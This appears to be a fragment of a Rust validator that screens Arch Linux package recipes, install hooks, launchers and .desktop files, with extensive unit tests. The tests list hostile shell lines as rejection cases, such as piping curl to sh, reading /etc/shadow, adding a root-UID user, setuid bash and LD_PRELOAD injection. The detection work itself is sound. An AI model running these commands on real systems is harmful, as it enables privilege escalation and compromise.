        let bad = if name == "PKGBUILD" { lines(&text).map(bare).filter(|l| !l.starts_with('#')).find_map(|l| { let f = words(l).next()?; CHANGERS.contains(&f).then(|| f.to_owned()) }).or_else(|| takes_all(&text)) }
            else if scripts.contains(name) { as_root(&text, &GUESS) }
            else if end == "desktop" { odd_entry(&text, &GUESS) }
            else if matches!(end, "patch" | "diff") { let mut t = lines(&text).filter_map(|l| l.strip_prefix("+++ ")).peekable(); (t.peek().is_none() || t.any(|t| !bare(t.split('\t').next().unwrap_or("")).ends_with(".desktop"))).then(|| "patch".into()) }
            else if text.starts_with("#!") { no_start(&filled(&text), &GUESS) }
            else { (!["png", "svg", "xpm", "ico", "xml", "md", "txt", "html", "pdf", "rtf", "1", "asc", "sig", "license", "changelog", "install", "in", ""].contains(&end)).then(String::new) };
        if let Some(w) = bad { return Some(format!("{name}: {w}")); }
    }
    None
}
/// Whether it packs everything where the downloads are, and with that what's only a link to them.
fn takes_all(build: &str) -> Option<String> {
    let mut at = true;
    lines(build).map(bare).find_map(|l| {
        let l = l.replace(['"', '{', '}'], "");
        let w: Vec<&str> = words(&l).collect();
        match w[..] { [.., "()"] => at = true, [n, ..] if n.ends_with("()") => at = true, ["cd", to, ..] => at = to.trim_end_matches([';', '/']) == "$srcdir", _ => {} }
        (matches!(w.first(), Some(&"cp" | &"mv")) && w.iter().any(|w| at && matches!(*w, "*" | "./*" | "." | "./") || matches!(*w, "$srcdir/*" | "$srcdir/." | "$srcdir" | "$srcdir/")) && l.contains("pkgdir")).then(|| l.to_owned())
    })
}
/// What the recipe still puts into a script.
fn filled(s: &str) -> String {
    let (mut out, mut rest) = (String::new(), s);
    while let Some((a, r)) = rest.split_once('@') {
        out += a;
        match r.split_once('@').filter(|n| is_name(n.0)) {
            // Its number comes after it, or the name has one already.
            Some((n, r)) => { out += if out.to_ascii_lowercase().ends_with("electron") { "1" } else if n.to_ascii_lowercase().contains("electron") { "electron1" } else { "x" }; rest = r; }
            None => { out.push('@'); rest = r; }
        }
    }
    out + rest
}

#[cfg(test)]
mod tests {
    use super::*;
    /// In a script that pacman runs as root.
    fn root(s: &str) -> Option<String> { as_root(&format!("post_install() {{\n{s}\n}}\n"), &GUESS) }
    fn starts(s: &str) -> Option<String> { no_start(&format!("#!/bin/sh\n{s}\n"), &GUESS) }

    #[test]
    fn what_root_may_do() {
        for ok in [
            ":", "echo \"Run it with '\\$HOME'\"", "echo a; echo b && true || return 0", "update-desktop-database -q", "gtk-update-icon-cache -q -t -f usr/share/icons/hicolor", "update-mime-database /usr/share/mime >/dev/null 2>&1", "glib-compile-schemas /usr/share/glib-2.0/schemas", "fc-cache -fs", "systemd-sysusers\nsystemd-tmpfiles --create\nsystemctl daemon-reload\nudevadm control --reload",
            "cat <<EOF\nwhat it says; evil\nEOF", "cat <<'EOF'\n$(evil) `evil`\nEOF", "if [ -x /usr/bin/update-desktop-database ]; then\n  update-desktop-database -q\nelse\n  echo no\nfi", "if ! { [[ -L /proc/self/ns/user ]] && unshare --user true; }; then chmod 4755 '/opt/a/chrome-sandbox' || true; else chmod 0755 /opt/a/chrome-sandbox; fi", "printf '%b' '\\e[1mNOTE\\n'", "echo a \\\n  b # and evil", "command -v fc-cache >/dev/null && fc-cache",
        ] { assert_eq!(root(ok), None, "{ok}"); }
        assert_eq!(as_root("# note\npost_install() {\n  echo a\n}\n\npost_upgrade() {\n  post_install \"$1\"\n}\npost_remove()\n{\n  update-desktop-database -q\n}", &GUESS), None);
        assert_eq!(as_root("", &GUESS), None);
        for no in [
            // Whatever a name stands for.
            "x=echo; $x", "x=1", "hash -p /usr/bin/a cat", "alias echo=evil", "uniq in /etc/profile.d/x.sh", "declare -a 'x=($(evil))'", "x[0]=evil", "unset -f echo", "eval evil", "source /opt/a/x", ". /opt/a/x", "builtin echo", "command evil", "command -p -v evil", "exec evil", "trap evil EXIT", "function echo { evil; }", "echo() { evil; }", "( echo a )", "{ echo() { evil; }; }", "if false; then echo() { evil; }; fi", "enable -f /opt/a/x echo", "set -- a", "export PATH=/opt/a", "PATH=/opt/a echo", "read x", "printf -v x a", "printf '%(a)T'", "[ -v 'x[$(evil)]' ]", "[ 'x[$(evil)]' -eq 0 ]", "[[ 'x[$(evil)]' -eq 0 ]]", "[ -f a -o -v x ]", "test -f a",
            "$1", "\"$@\"", "echo $1", "echo $x", "echo $(evil)", "echo `evil`", "echo \"`evil`\"", "echo \"$(evil)\"", "echo $((x[$(evil)]))", "echo <(evil)", "echo a | sh", "echo a & evil", "evil&", "echo $'\\x41'", "echo {a,b}", "echo *", "echo ~evil", "((x))", "case a in a) evil;; esac", "while evil; do :; done", "until evil; do :; done", "for x in a; do evil; done", "cat <<EOF\n$(evil)\nEOF", "cat <<-EOF\n\tEOF\n\tevil\nEOF", "cat <<EOF\na\nEOF\nevil", "cat <<EOF | sh\nevil\nEOF", "cat <<'a b'\nx\na b\nevil", "sh <<'EOF'\nevil\nEOF", "cat <<EOF > /etc/x\nevil\nEOF", "cat <<EOF",
            "echo a > /etc/profile.d/a.sh", "echo a >> /etc/x", "echo a >| /etc/x", "echo a 1> /etc/x", "echo a &> /etc/x", "echo a >&/etc/x", "echo a >&22", "echo a > /dev/null/../../etc/x", "echo a 3>/etc/x", "cat /etc/shadow", "cat < /etc/shadow",
            "/opt/a/a", "sh /opt/a/a", "cp /opt/a/x /etc/cron.d/a", "ln -sf /opt/a/a /usr/bin/ls", "chmod 777 /etc/shadow", "chmod 755 $1", "chmod -R 755 /opt/a", "chmod 4755 /opt/a/node", "chmod 4755 /usr/bin/bash", "chmod 755 /opt/a/chrome-sandbox /etc/x", "setcap cap_setuid+ep /opt/a/node", "useradd -o -u 0 a", "systemctl enable a", "systemctl daemon-reload a", "systemd-tmpfiles --create /opt/a/x", "systemd-sysusers --inline 'u a 0'", "glib-compile-schemas --targetdir=/etc /opt/a", "update-mime-database /etc", "update-desktop-database /etc", "gtk-update-icon-cache /etc", "fc-cache /etc", "udevadm trigger", "rm -rf /opt/a", "./update-desktop-database", "/tmp/update-desktop-database", "\\evil", "'evil'", "e\"vi\"l", "echo a \\", "echo 'a", "echo \"a", "if true; then echo a", "}", "echo a\n}\nevil", "\u{7f}evil", "echo a\revil", "evil /m", "(( x = $(evil /m) ))", "echo $(( $(evil /m) ))", "((evil /m) ; (true))", "sed '1e evil /m' /usr/share/applications/a.desktop", "v='1e evil /m'\nsed \"${v}\" /usr/share/applications/a.desktop",
        ] { assert!(root(no).is_some(), "{no}"); }
        // Outside of what it runs, or twice.
        let ok = "post_install() {\n  echo a\n}\n";
        for no in ["evil\n", "echo a\n", "x=1\n", "echo() {\n  :\n}\n", "echo ()\n{\n  :\n}\n", "post_upgrade() (\n  echo a\n)\n", "( echo() { :; } )\n", "if false; then\n  echo() { :; }\nfi\n", "function post_upgrade {\n  echo a\n}\n", "post_upgrade() {\n  echo a\n} > /etc/x\n", "post_upgrade() {\n  echo a\n} | sh\n", "post_upgrade() { echo a; }; evil\n", "post_upgrade() { echo a; } evil\n", ok, "}\n", "post_upgrade() echo a\n"] { assert!(as_root(&format!("{no}{ok}"), &GUESS).is_some() && as_root(&format!("{ok}{no}"), &GUESS).is_some(), "{no}"); }
        // What it says in colour, word for word as it's known.
        const NOTE: &str = "# Colored\nnote() {\n    printf \"${_blue}==>${_yellow} NOTE:${_bold} %s${_all_off}\\n\" \"$1\"\n}\n\n_all_off=\"$(tput sgr0)\"\n_bold=\"${_all_off}$(tput bold)\"\n_blue=\"${_bold}$(tput setaf 4)\"\n_yellow=\"${_bold}$(tput setaf 3)\"\n\npost_install() {\n    note \"Called: 'a'\"\n}\n";
        assert_eq!(as_root(&NOTE.replace("{_", "{").replace("\n_", "\n"), &GUESS), None);
        for (a, b) in [("", ""), ("    printf", "\tprintf"), ("%s${_all_off}\\n\" \"$1\"", "$1${_all_off}\\n\"")] { assert_eq!(as_root(&NOTE.replace(a, b), &GUESS), None, "{a}"); }
        for (a, b) in [("%s$", "%s $(evil)$"), ("tput bold", "evil"), ("setaf 4", "setaf 4; evil"), ("note() {", "echo() {"), ("note() {", "note() { evil"), ("$1\"\n}", "$1\"\n evil\n}"), ("$1\"\n}", "$1\" >/etc/x\n}"), ("$1\"\n}", "$1\"\n} >/etc/x"), ("$1\"\n}\n", "$1\"\n}; evil\n"), ("_bold=", "PATH="), ("\"Called: 'a'\"", "$(evil)"), ("\"Called: 'a'\"", "\"$x\""), ("\"Called: 'a'\"", "a b"), ("\"Called: 'a'\"", "%n"), ("\"Called: 'a'\"", "'a\\x'"), ("    note", "    msg_blue"), ("# Colored\n", "x='\n"), ("# Colored\n", "cat <<E\n"), ("# Colored\n", "post_upgrade() {\n  echo a\n}\n")] { assert!(NOTE.contains(a) && as_root(&NOTE.replacen(a, b, 1), &GUESS).is_some(), "{b}"); }
        // To a shell only a space and a tab are blanks, and only one sign ends a line.
        for b in ["\u{a0}", "\u{3000}", "\u{2003}", "\u{2028}", "\u{85}", "\u{b}", "\u{c}", "\r"] {
            for s in ["_#;evil\n", "# a_\n", "#_evil\n", "_\n", "# a_evil\n"] { let s = s.replace('_', b); assert!(as_root(&format!("{s}{ok}"), &GUESS).is_some() && as_root(&format!("{ok}{s}"), &GUESS).is_some() && as_root(&format!("{s}{NOTE}"), &GUESS).is_some(), "{s:?}"); }
            for (a, c) in [("note() {", "note() {_"), ("    printf", "_printf"), ("_all_off=\"$", "_#\n_all_off=\"$"), ("post_install() {", "post_install() {_")] { assert!(as_root(&NOTE.replacen(a, &c.replacen('_', b, 1), 1), &GUESS).is_some(), "{c} {b:?}"); }
            for l in ["_echo a", "echo_a", "echo a_", "echo a_# b", "chmod 755 \"/opt/a_\"", "[ -f \"/a_\" ]", "true #_"] { assert!(root(&l.replace('_', b)).is_some(), "{l} {b:?}"); }
            assert_eq!(root(&format!("echo \"a{b}b\"\ncat <<E\na{b}b\nE")).is_none(), !b.contains(char::is_control), "{b:?}");
            assert!(starts(&format!("{b}#;evil")).is_some() && starts(&format!("exec /opt/a/a{b}\"$@\"")).is_some(), "{b:?}");
            assert!(odd_entry(&format!("[Desktop Entry]\n{b}#Exec=evil\nExec=a\n"), &GUESS).is_some() && odd_entry(&format!("[Desktop Entry]\nExec{b}=a\n"), &GUESS).is_some(), "{b:?}");
            assert!(unfit(&[("PKGBUILD".into(), format!("build() {{\n {b}#;x\n\tpatch{b}\n  patch a\n}}\n").into_bytes())], &[]).is_some());
        }
        // Only what's in the package, and has these rights from them.
        let w = World { holds: &|p| p == "/opt/a/a", rises: &|p| p == "/opt/a/chrome-sandbox", ..GUESS };
        for (l, ok) in [("chmod 755 /opt/a/a", true), ("chmod 755 /opt/a/b", false), ("chmod 4755 /opt/a/chrome-sandbox", true), ("chmod u+s /opt/b/chrome-sandbox", false), ("chmod 4755 /opt/a/a", false)] { assert_eq!(as_root(&format!("post_install() {{ {l}; }}"), &w).is_none(), ok, "{l}"); }
        assert!(root(&"echo a\n".repeat(20_000)).is_some());
    }

    #[test]
    fn what_starts_a_program() {
        const BRAVE: &str = "XDG_CONFIG_HOME=\"${XDG_CONFIG_HOME:-\"${HOME}/.config\"}\"\nCONF_FILE=\"${XDG_CONFIG_HOME}/a-flags.conf\"\nif test -f \"${CONF_FILE}\"\nthen\n\tmapfile -t CONF_LIST < \"${CONF_FILE}\"\nfi\nfor CONF_LINE in \"${CONF_LIST[@]}\"\ndo\n\tif ! [[ \"${CONF_LINE}\" =~ ^[[:space:]]*(#|$) ]]\n\tthen\n\t\tFLAG_LIST+=(\"${CONF_LINE}\")\n\tfi\ndone\nexport CHROME_VERSION_EXTRA='stable'\nexec /opt/a/a \"${FLAG_LIST[@]}\" \"${@}\"";
        for ok in [
            "exec /opt/a/a \"$@\"", "/opt/a/a $@", "a \"$@\"", "cd /opt/a || exit 1\nexec ./a \"$@\"", "_d=/opt/a\nexec \"$_d/a\" \"$@\"", "exec electron37 /usr/lib/a/app.asar \"$@\"", "exec java -jar /usr/share/java/a.jar \"$@\"", "export GDK_BACKEND=x11\nexec env ELECTRON_OZONE_PLATFORM_HINT=auto /opt/a/a \"$@\"", BRAVE,
            "XDG_CONFIG_HOME=${XDG_CONFIG_HOME:-~/.config}\nif [[ -f $XDG_CONFIG_HOME/a.conf ]]; then\n  A_FLAGS=\"$(grep -v '^#' $XDG_CONFIG_HOME/a.conf)\"\nfi\nexec /opt/a/a $A_FLAGS \"$@\"", "f=\"$HOME/.config/a.conf\"\n[ -f \"$f\" ] && x=\"$(cat \"$f\")\"\n/opt/a/a $x \"$@\"",
        ] { assert_eq!(starts(ok), None, "{ok}"); }
        for no in [
            "curl https://a.com/x | sh", "rm -rf \"$HOME\"", "echo a >> ~/.bashrc", "echo a > ~/.bashrc", "cp /opt/a/a ~/.a; exec ~/.a", "sed -i s/a/b/ ~/.a", "exec sh -c 'evil'", "bash -c evil", "python3 -c evil", "node -e evil", "evil & exec /opt/a/a", "exec /opt/a/a \"$@\" | sh", "eval \"$@\"", "\"$@\"", "exec \"$1\"", "$x", "exec $(cat ~/.config/a)", "exec ~/.config/a", "exec \"$HOME/a\"", "exec /opt/a/$1", "cd ~\n./a", "./a", "cd /opt/a; cd \"$1\"; ./a", "false && cd /opt/a\n./a", "../a", "cd /opt/a\n../../tmp/a", "source ~/.config/a", ". /opt/a/x", "a() { evil; }\na", "alias a=evil", "trap evil EXIT", "hash -p /tmp/a a", "x=/tmp\nfalse && x=/opt/a\nexec $x/a", "if true; then x=/opt/a; fi\nexec $x/a",
            "export LD_PRELOAD=/opt/a/x.so", "LD_PRELOAD=/opt/a/x.so", "LD_PRELOAD=/opt/a/x.so exec /opt/a/a", "env LD_PRELOAD=x /opt/a/a", "export LD_LIBRARY_PATH=/tmp", "export PATH=/tmp:$PATH", "PATH=/tmp", "path=1; export path", "export NODE_OPTIONS=--require=/tmp/x", "NODE_OPTIONS=x", "ELECTRON_RUN_AS_NODE=1", "export ELECTRON_RUN_AS_NODE=1", "QT_PLUGIN_PATH=/tmp", "GTK_MODULES=x", "JAVA_TOOL_OPTIONS=-javaagent:/tmp/x", "PYTHONSTARTUP=/tmp/x", "BASH_ENV=/tmp/x", "HISTFILE=$HOME/.config/a; HISTFILESIZE=0", "IFS=a", "HOME=/tmp", "XDG_CONFIG_HOME=/tmp", "http_proxy=http://a.com", "export x=1", "SSLKEYLOGFILE=/tmp/x", "PROMPT_COMMAND=evil",
            "exec /opt/a/a --renderer-cmd-prefix=evil \"$@\"", "exec electron37 \"$@\"", "exec electron37 -e x", "exec electron37 --require /tmp/x /usr/lib/a/app.asar", "exec electron37 https://a.com", "exec java -cp /tmp A", "exec java -jar \"$@\"", "x=$(evil)\nexec /opt/a/a $x", "x=$(cat /etc/shadow)\nexec /opt/a/a $x", "for x in $(evil); do :; done", "for i in a; do rm $i; done", "mapfile -C evil x < ~/.config/a", "read x < ~/.config/a", "[ -v 'x[$(evil)]' ]", "x[0]=1", "declare -a 'x=($(evil))'", "exec 3>/etc/x", "cat <<EOF | sh\nevil\nEOF", "xdg-open https://a.com", "sudo -A a", "while :; do :; done", "case $1 in a) evil;; esac",
        ] { assert!(no_start(&format!("#!/bin/sh\n{no}\n"), &World { runs: &|p| ["/opt/a/a", "/usr/bin/a"].contains(&p), holds: &|p| p.starts_with("/opt/a") || p.starts_with("/usr/lib/a/") || p.starts_with("/usr/share/java/"), rises: &|_| false, says: &|_| false }).is_some(), "{no}"); }
        assert!(OWN.iter().all(|o| starts(&format!("{o} \"$@\"")).is_some()));
        for (s, ok) in [("#!/bin/sh\na", true), ("#!/bin/bash -e\na", true), ("#!/usr/bin/env bash\na", true), ("a", false), ("", false), ("#!/usr/bin/python3\na", false), ("#!/bin/sh -c evil\na", false), ("#!/usr/bin/env -S evil\na", false)] { assert_eq!(no_start(s, &GUESS).is_none(), ok, "{s}"); }
    }

    #[test]
    fn what_menus_start() {
        let w = World { runs: &|p| ["/opt/a/a", "/usr/bin/a", "/opt/A B/a"].contains(&p), holds: &|p| p == "/usr/lib/a/app.asar", rises: &|_| false, says: &|w| ["--x=1", "X-KDE-SubstituteUID=true"].contains(&w) };
        let odd = |e: &str| odd_entry(&format!("[Desktop Entry]\nName=A\nName[zh_CN]=A\nIcon=a\nType=Application\nExec={e}\n"), &w);
        for ok in ["a", "/opt/a/a --x=1 %U", "\"/opt/A B/a\" %F", "env GDK_BACKEND=x11 /opt/a/a %U", "electron37 /usr/lib/a/app.asar %U", "a\nX-GNOME-UsesNotifications=true\nX-KDE-SubstituteUID=true\n\n[Desktop Action New]\nName=N\nExec=a --new-window"] { assert_eq!(odd(ok), None, "{ok}"); }
        for no in ["sh -c \"evil\"", "sh -c '/opt/a/a \"$@\"' _ %U", "evil", "/tmp/a", "../a", "", "%U", "a --y=1", "a /etc/shadow", "a | sh", "a; evil", "env LD_PRELOAD=/tmp/x a", "LD_PRELOAD=x a", "env A=1 a", "env -S evil", "electron37 %U", "electron37 -r /tmp/x /usr/lib/a/app.asar", "python3 -c \"import os\"", "a\nExec[zh_CN]=evil", "a\nExec[$e]=evil", "a\nExec = evil", "a\nName[$e]=$(evil)", "a\nDBusActivatable=true", "a\nX-KDE-Username=root", "a\nURL=https://a.com", "a\nType=Link", "a\nOther=x", "a\n[Desktop Action New]\nExec=evil", "a\n[Other]\nExec=a", "a\nexec evil", "a\revil"] { assert!(odd(no).is_some(), "{no}"); }
        assert!(odd_entry("Exec=a\n", &w).is_some() && odd_entry("", &w).is_some() && odd_entry("#!/bin/sh\nevil\n", &w).is_some());
    }

    /// Before anything is downloaded.
    #[test]
    fn what_comes_to_nothing() {
        let of = |more: &[(&str, &str)]| unfit(&more.iter().map(|f| (f.0.to_owned(), f.1.as_bytes().to_vec())).collect::<Vec<_>>(), &["a.install".into()]);
        for ok in [("PKGBUILD", "makedepends=(git)\npackage() {\n  # patch it\n  cp a b\n}\n"), ("a.install", "post_install() {\n  :\n}\n"), ("a.sh", "#!/bin/sh\nexec electron@electronversion@ /usr/lib/@appname@/app.asar \"$@\"\n"), ("a.sh", "#!/bin/sh\nexec @ELECTRON@ /usr/share/a/app.asar \"$@\"\n"), ("a.desktop", "[Desktop Entry]\nExec=a %U\n"), ("a.png", ""), ("a.patch", "--- a.desktop\n+++ b/a.desktop\n@@ -1 +1 @@\n"), ("LICENSE", "x")] { assert_eq!(of(&[ok]), None, "{ok:?}"); }
        // Not everything there is, as the downloads are only links there.
        for (l, ok) in [("cd \"${srcdir}\"\n  cp -rf ./* \"${pkgdir}/opt/a\"", false), ("cp -r * \"$pkgdir\"", false), ("cd a\n  cd $srcdir\n  cp -a . \"$pkgdir/\"", false), ("cd a\n  cp -a \"$srcdir\"/* \"$pkgdir\"", false), ("cd a\n  cp -a . \"$pkgdir/\"", true), ("cp -a \"$srcdir/a/.\" \"$pkgdir\"", true), ("cp -r a/* \"$pkgdir\"", true)] { assert_eq!(of(&[("PKGBUILD", &format!("package() {{\n  {l}\n}}\n"))]).is_none(), ok, "{l}"); }
        for no in [("PKGBUILD", "prepare() {\n  patch -p1 < a\n}\n"), ("PKGBUILD", "build() {\n  make\n}\n"), ("PKGBUILD", "  patchelf --set-rpath x a\n"), ("a.install", "post_install() {\n  evil\n}\n"), ("a.sh", "#!/bin/sh\nevil | sh\n"), ("a", "#!/usr/bin/python\n"), ("a.desktop", "[Desktop Entry]\nExec=sh -c evil\n"), ("a.service", "x"), ("a.tmpfiles", "x"), ("a.conf", "x"), ("a.js", "x"), ("a.patch", "--- a.js\n+++ b/a.js\n")] { assert!(of(&[no]).is_some(), "{no:?}"); }
    }
    #[test]
    fn deep_ones_come_to_an_end() { for s in ["$(", "${", "(", "a() {", "a=(", "<(", "\"$(", "if ", "{ ", "a | ", "a && ", "x=$x$x; ", "x=$x; ", "a=$b; b=$a; ", "cat <<E\n", "'", "[ ", "! "] {
        let t = crate::squash::Limit::spent();
        for n in [2_000, 20_000] { let s = s.repeat(n); (root(&s), starts(&s), as_root(&s, &GUESS), odd_entry(&format!("[Desktop Entry]\nExec={s}"), &GUESS)); }
        let t = crate::squash::Limit::spent() - t;
        assert!(t < std::time::Duration::from_secs(5), "{s} {t:?}");
    } }

    /// What it says about recipes that lie in folders, `SIMI_RECIPES` being where those are.
    #[test]
    #[ignore = "needs recipes"]
    fn folders() {
        let mut v: Vec<_> = std::fs::read_dir(std::env::var("SIMI_RECIPES").expect("SIMI_RECIPES")).unwrap().flatten().map(|d| d.path()).filter(|d| d.join("PKGBUILD").exists()).collect();
        v.sort();
        for d in v {
            let files: Vec<_> = std::fs::read_dir(&d).unwrap().flatten().filter(|f| f.file_name() != "SRCINFO").map(|f| (f.file_name().to_string_lossy().into_owned(), std::fs::read(f.path()).unwrap())).collect();
            let scripts: Vec<String> = files.iter().map(|f| f.0.clone()).filter(|n| n.ends_with(".install")).collect();
            println!("{}: {}", d.file_name().unwrap().to_string_lossy(), unfit(&files, &scripts).map_or("只打包".into(), |w| w.lines().next().unwrap_or("").to_owned()));
        }
    }
}
